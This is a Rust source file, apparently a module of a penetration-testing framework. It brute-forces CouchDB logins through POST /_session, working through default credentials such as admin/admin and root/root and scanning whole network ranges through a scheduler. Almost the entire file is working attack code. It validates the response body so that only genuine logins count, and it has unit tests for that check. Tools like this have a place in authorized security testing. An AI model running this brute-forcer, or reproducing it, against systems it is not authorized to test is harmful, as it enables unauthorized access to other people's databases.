//! CouchDB credential brute-force via POST /_session.

use crate::module::{ModuleCtx, ModuleOutcome};
use anyhow::Result;
use std::time::Duration;

use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_PORT: u16 = 5984;

const DEFAULTS: &[(&str, &str)] = &[
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "couchdb"),
    ("admin", ""),
    ("root", "root"),
];

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "CouchDB Bruteforce".to_string(),
        description:
            "Tests CouchDB authentication via POST /_session. Single-target — scheduler does \
             CIDR / random / file fan-out."
                .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec!["https://docs.couchdb.org/en/stable/api/server/authn.html".to_string()],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(5984),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }
    let cancel = ctx.cancel.clone();
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "couchdb",
            default_port: DEFAULT_PORT,
            source_module: "creds/generic/couchdb_bruteforce",
            defaults: DEFAULTS,
            password_only: false,
            skip_precheck: false,
        },
        move |host, port, user, pass, timeout| {
            let cancel = cancel.clone();
            async move {
                if cancel.is_cancelled() {
                    return LoginResult::Error {
                        message: "cancelled".to_string(),
                        retryable: false,
                    };
                }
                probe(&host, port, &user, &pass, timeout).await
            }
        },
    )
    .await
}

fn is_valid_session_body(body: &str) -> bool {
    serde_json::from_str::<serde_json::Value>(body).is_ok_and(|v| {
        v.get("ok").and_then(serde_json::Value::as_bool) == Some(true)
            && !matches!(v.get("name"), Some(serde_json::Value::Null))
    })
}

async fn probe(host: &str, port: u16, user: &str, pass: &str, timeout: Duration) -> LoginResult {
    let client = match crate::utils::build_http_client(timeout) {
        Ok(c) => c,
        Err(e) => {
            return LoginResult::Error {
                message: format!("http client: {e}"),
                retryable: false,
            };
        }
    };
    let scheme = crate::utils::exploit_helper::scheme_for(port);
    let url = format!(
        "{}/_session",
        crate::utils::sanitize::build_base_url(scheme, host, port)
    );
    let body = format!(
        "name={}&password={}",
        crate::utils::url_encode(user),
        crate::utils::url_encode(pass)
    );
    let resp = client
        .post(&url)
        .header("Content-Type", "application/x-www-form-urlencoded")
        .body(body)
        .send()
        .await;
    let resp = match resp {
        Ok(r) => r,
        Err(e) => {
            return LoginResult::Error {
                message: format!("post: {e}"),
                retryable: e.is_timeout() || e.is_connect(),
            };
        }
    };
    let status = resp.status().as_u16();
    match status {
        200 => {
            // CouchDB POST /_session returns 200 + {"ok":true,...} on a real login.
            // Require the JSON body to confirm it, so a non-CouchDB service (or an
            // HTML page) that answers 200 isn't recorded as a valid credential.
            match crate::utils::network::read_http_body_text_capped(resp, 64 * 1024).await {
                Ok(body) if is_valid_session_body(&body) => LoginResult::Success,
                Ok(_) => LoginResult::AuthFailed,
                Err(e) => LoginResult::Error {
                    message: format!("body: {e}"),
                    retryable: false,
                },
            }
        }
        401 | 403 => LoginResult::AuthFailed,
        429 | 500..=599 => LoginResult::Error {
            message: format!("transient status {status}"),
            retryable: true,
        },
        other => LoginResult::Error {
            message: format!("unexpected status {other}"),
            retryable: false,
        },
    }
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/couchdb_bruteforce",
    native
);

#[cfg(test)]
mod tests {
    use super::is_valid_session_body;

    #[test]
    fn valid_session_body_requires_ok_true_json() {
        let ok_compact = is_valid_session_body(r#"{"ok":true,"name":"admin","roles":["_admin"]}"#);
        let ok_spaced = is_valid_session_body(r#"{"ok": true, "name": "admin"}"#);
        let admin_party = is_valid_session_body(r#"{"ok":true,"name":null,"roles":["_admin"]}"#);
        let ok_false = is_valid_session_body(r#"{"ok":false}"#);
        let html = is_valid_session_body(r#"<html>"ok":true</html>"#);

        assert!(ok_compact); // audit-allow: test
        assert!(ok_spaced); // audit-allow: test
        assert!(!admin_party); // audit-allow: test
        assert!(!ok_false); // audit-allow: test
        assert!(!html); // audit-allow: test
    }
}
